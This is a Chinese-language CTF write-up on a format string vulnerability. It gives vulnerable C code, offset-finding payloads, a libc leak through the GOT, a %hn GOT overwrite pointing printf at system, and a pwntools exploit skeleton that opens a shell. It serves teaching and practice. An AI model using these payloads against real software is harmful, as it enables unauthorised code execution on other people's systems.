## 01_leak_and_write 格式化字符串练习

### 题目定位

- **类型**：格式化字符串漏洞（任意读 + 任意写）。
- **目标**：
  1. 利用 `%p/%s` 等实现信息泄露（如泄露 libc 地址）；
  2. 利用 `%n/%hn` 实现任意地址写，劫持控制流（如改 GOT 为 `system`）。

### 题目设定（抽象描述）

- 程序关键代码：

```c
char name[0x100];

void vuln() {
    char buf[0x100];
    printf("name: ");
    read(0, name, 0x100);

    printf("msg: ");
    read(0, buf, 0x100);

    printf(buf);          // 漏洞点：buf 内容被当作格式化字符串
}
```

- 特点：
  - `printf(buf)`：完全可控的格式化字符串。
  - 存在动态链接函数，如 `printf/puts` 等，可用于泄露 libc。
  - 可通过任意写（%n）改写 GOT 表，将某函数改为 `system`。

保护信息（典型设置）：

- Canary：可有可无（本题不依赖）。
- NX：Enabled。
- PIE：Disabled 或 Enabled（若为 PIE，可先泄露基址）。

### 解题思路总览

1. 通过构造格式化字符串，确定我们可控数据在栈上的偏移（第几个参数）。
2. 使用 `%p/%s` 配合 `$` 指定参数序号，实现任意地址读：
   - 泄露 GOT 表中某函数地址 → 计算 libc 基址。
3. 构造带 `%n/%hn` 的 payload，实现任意地址写：
   - 把某 GOT 表项改写为 `system`。
4. 触发被修改的函数调用，实际执行 `system("/bin/sh")`。

### 关键细节

#### 1. 定位偏移（第几个参数）

构造类似 payload：

```text
AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.
```

观察输出：

- 当某个 `%p` 输出为 `0x41414141...` 或含有 `0x4141414141414141` 时，说明对应参数位置是我们可控的 `AAAA`。
- 记住这是第几位，比如 `%7$p`。

后续可用：

```text
%7$p
%7$s
%7$n
```

来访问或写入与该参数相关的地址。

#### 2. 任意读：泄露 GOT / libc

目标：读取某个 GOT 表项（如 `printf@got`）的内容。

思路：

1. 在输入中先写入目标地址（例如放在 `name` 或 `buf` 前部）。
2. 通过偏移定位，用 `%x$s` 形式把该地址当作指针读取。

示意结构（假设我们的地址是第 N 个参数）：

```text
[8 字节：printf@got 地址][后面跟着]%"N$s"
```

这样 `printf` 会把第 N 个参数当作 `char*`，打印 `printf@got` 指向的内容，即真实地址。

#### 3. 任意写：改写 GOT（%n/%hn）

`%n` 的行为：

- 将当前已输出字符数写入对应参数指向的地址。

64 位下常用 `%hn` 分两次写入：

- 低 2 字节、高 2 字节分别写。
- 避免一次写入大数，方便控制输出长度。

典型做法（简化说明）：

1. 在输入开头顺序放入两个地址：`addr_low` 和 `addr_high`，分别指向目标地址的低 2 字节和高 2 字节。
2. 通过前面输出一定数量的字符，控制「当前已输出字符数」，然后配合 `%M$hn` 写低 2 字节；
3. 再次输出适量字符，配合 `%K$hn` 写高 2 字节。

示意结构（仅说明思路，具体数值需按题目实际地址计算）：

```text
[addr_low][addr_high]AAAA
%<pad1>c%M$hn    # 第一次写：把 pad1 写入 addr_low 指向的地址
%<pad2>c%K$hn    # 第二次写：把 pad2 写入 addr_high 指向的地址
```

其中：

- `M$ / K$` 表示第 M / K 个参数（即 `addr_low/addr_high` 在参数列表中的位置）；
- `<pad1>/<pad2>` 为控制输出总长度的数值，使最终写入的 16 位值等于我们希望的低 2 字节 / 高 2 字节。

#### 4. 最终控制流劫持

- 选一个会在后续被调用的函数（如 `printf/puts/exit`）。
- 把其 GOT 表项改为 `system` 地址。
- 当程序再次调用该函数时，实际上执行 `system(原本的参数)`：
  - 例如：`printf(name)` 被改写后，若 `name="/bin/sh"`，则等价于 `system("/bin/sh")`。

### pwntools 利用骨架（思路性代码）

```python
from pwn import *

context.binary = elf = ELF('./pwn')
libc = ELF('./libc.so.6')

def main():
    # p = process('./pwn')
    p = remote('ip', port)

    printf_got = elf.got['printf']

    # 1. 利用 fmtstr 泄露 printf@got
    fmt = FmtStr(execute_fmt=lambda payload: send_and_recv(p, payload))
    printf_addr = fmt.leak(printf_got)

    libc_base   = printf_addr - libc.symbols['printf']
    system_addr = libc_base + libc.symbols['system']

    # 2. 利用 fmtstr 写 printf@got = system_addr
    writes = {printf_got: system_addr}
    fmt.write(writes)

    # 3. 触发 printf("/bin/sh")
    p.sendline(b'/bin/sh\x00')
    p.interactive()

if __name__ == '__main__':
    main()
```

> 说明：上述使用 `FmtStr` 辅助类是 pwntools 的高级用法，本题也可以手工计算 `%n/%hn` 的填充值，这里主要记录整体思路。

### 总结要点

- 格式化字符串的两个核心能力：
  - 任意读：`%p/%s` + `$` 指定第 N 个参数。
  - 任意写：`%n/%hn` 把「输出长度」写到指定地址。
- 典型套路：
  - 泄露 libc 或 canary；
  - 改写 GOT / 函数指针 / 全局变量；
  - 结合 ret2libc / ROP 拿到 shell。

### 常见坑 / 细节补充

- **1. 64 位下的 `\x00` 截断问题**
  - 当把地址直接放在字符串中时，若地址中包含 `\x00`，后面的内容可能在 C 字符串处理时被截断；
  - 通常会把地址单独通过 `read` 写入到全局数组 / bss 中，避免被字符串函数截断。

- **2. `%n` 写入的是「总输出长度」**
  - 输出内容包含所有普通字符和前面的 `%c/%s` 等产生的字符；
  - 调试时可以先构造简单的 `%x%n` 看看实际写入了多少，再根据结果调整填充长度。

- **3. 对齐与参数序号**
  - 32 位和 64 位下参数在栈上的布局略有差异，同一 payload 在不同平台偏移不同；
  - 推荐在每道题目中都重新用 `AAAA.%p.%p...` 方式找一次偏移，不要直接照搬旧题的 `%7$p/%8$p`。

